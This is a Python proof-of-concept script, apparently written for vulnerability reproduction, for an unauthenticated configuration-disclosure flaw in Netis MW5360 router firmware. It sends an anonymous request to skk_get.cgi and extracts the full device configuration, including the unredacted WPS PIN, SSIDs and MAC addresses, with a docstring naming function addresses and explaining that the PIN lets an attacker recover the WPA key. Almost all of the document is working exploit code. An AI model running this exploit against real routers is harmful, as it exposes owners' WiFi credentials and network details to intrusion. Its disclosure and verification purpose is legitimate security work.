#!/usr/bin/env python3
"""VULN-mw5360-13 - Netis MW5360 V1.0.1.7563 unauthenticated device-configuration
disclosure through skk_get.cgi (includes the WPS PIN).

skk_get.cgi is registered in IGD_CGI_FUN_MAP with flags == 2, so
IGD_GetCgiHandler (0x407900) returns its handler (skk_get 0x413720) before any
login check.  skk_get takes the "app" parameter, looks it up in the getter
table and calls loop_get (0x413400) which serialises the device's whole
configuration as one JSON object -- ~1045 fields / ~18.9 KB in the default
state -- regardless of the app value.

The JSON serialiser does redact some credential fields when the caller is not
logged in (login_flag == 0, global 0x440ac0): in the output path around
0x411550-0x411730 the code blank/Base64-encodes fields whose name contains
"password"/"Password"/"wpaPsk"/"wscPsk".  That redaction does NOT cover
`wscPin` (the WPS PIN): every one of the six wlan entries is returned with a
non-empty 8-digit `wscPin`, and `wscEnabled` is 1 by default.  The same
anonymous response also carries the SSIDs, MAC addresses, DHCP range, LAN
subnet, remote-management port table, DDNS domain, NTP server, and the
complete firewall/filter/QoS/schedule configuration.

Checks (all must hold for PASS):
  1. context: the request carries no Cookie and the response reports
     "login_flag":"0" (anonymous);
  2. leak: the 200 response is a full config JSON with >= 900 fields and
     > 10 KB of data;
  3. leak: a non-empty 8-digit WPS PIN is present ("wscPin":"NNNNNNNN");
  4. leak: the WPS feature is enabled in the same response ("wscEnabled":"1");
  5. leak: SSIDs (base64) and MAC addresses are present;
  6. control: the same response blanks the password-bearing fields it does
     recognise ("wpaPsk":"" / "password":"" / "ddnsPassword":"") -- showing
     the vendor's own redaction logic and that wscPin is not covered by it.

CVSS 3.1: AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N = 7.5 (High).
The High confidentiality rating is anchored on the WPS PIN: with WPS enabled
the PIN is the credential that allows WPS enrolment and recovery of the WPA
PSK without the WiFi password; the rest of the config dump is additional
exposure.

Usage:
    python3 poc/vuln-mw5360-13-unauth-config-disclosure.py --target http://127.0.0.1:PORT
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-13-unauth-config-disclosure.py --target 127.0.0.1 --port PORT
"""
import argparse
import json
import os
import re
import sys
import traceback
import urllib.error
import urllib.request

STATE = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("latin1", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("latin1", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={host} port={port}")

    checks = Checks()

    # 1. anonymous request (no Cookie header is sent anywhere in this PoC)
    st, body = http_request(base + STATE)
    checks.add("context: no cookie sent and response reports login_flag=0",
               st == 200 and '"login_flag":"0"' in body,
               f"HTTP {st} body[:120]={body[:120]!r}")

    # 2. full configuration dump
    fields = re.findall(r'"([A-Za-z0-9_]+)"\s*:', body)
    checks.add("leak: unauthenticated skk_get returns the full config JSON (>=900 key/value pairs)",
               len(body) > 10000 and len(fields) >= 900,
               f"len={len(body)} key_value_pairs={len(fields)} distinct_keys={len(set(fields))}")

    # 3. WPS PIN
    pins = re.findall(r'"wscPin"\s*:\s*"([0-9]{8})"', body)
    checks.add("leak: non-empty 8-digit WPS PIN exposed (wscPin)",
               bool(pins), f"wscPin={pins[0] if pins else None} occurrences={len(pins)}")

    # 4. WPS enabled
    m = re.search(r'"wscEnabled"\s*:\s*"([^"]*)"', body)
    checks.add("leak: WPS enabled by default in the same response (wscEnabled=1)",
               bool(m) and m.group(1) == "1", f"wscEnabled={m.group(1) if m else None}")

    # 5. SSID + MAC
    ssids = [s for s in re.findall(r'"ssid"\s*:\s*"([^"]*)"', body) if s]
    macs = re.findall(r'"nic0Addr"\s*:\s*"([0-9a-fA-F:]{17})"', body)
    checks.add("leak: SSID (base64) and MAC addresses exposed",
               bool(ssids) and bool(macs),
               f"ssid[0]={ssids[0] if ssids else None} nic0Addr={macs[0] if macs else None}")

    # 6. control: credential fields the vendor does redact are blank here
    redacted = re.findall(r'"(wpaPsk|password|ddnsPassword|ftpPassword|pppPassword)"\s*:\s*""', body)
    checks.add("control: vendor redacts password-bearing fields (wpaPsk/password/...) for anonymous callers",
               len(redacted) >= 3,
               f"blank credential fields={sorted(set(redacted))[:6]} count={len(redacted)}")

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    ok = checks.all_ok
    finish("PASS" if ok else "FAIL",
           ("unauthenticated GET skk_get.cgi returned %d bytes / %d key-value pairs with login_flag=0, "
            "including wscPin=%s (WPS enabled, wscEnabled=1), SSID and MAC; the same response "
            "blanks wpaPsk/password but not wscPin")
           % (len(body), len(fields), pins[0] if pins else "?")
           if ok else "one or more checks failed (see [FAIL] lines above)")


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
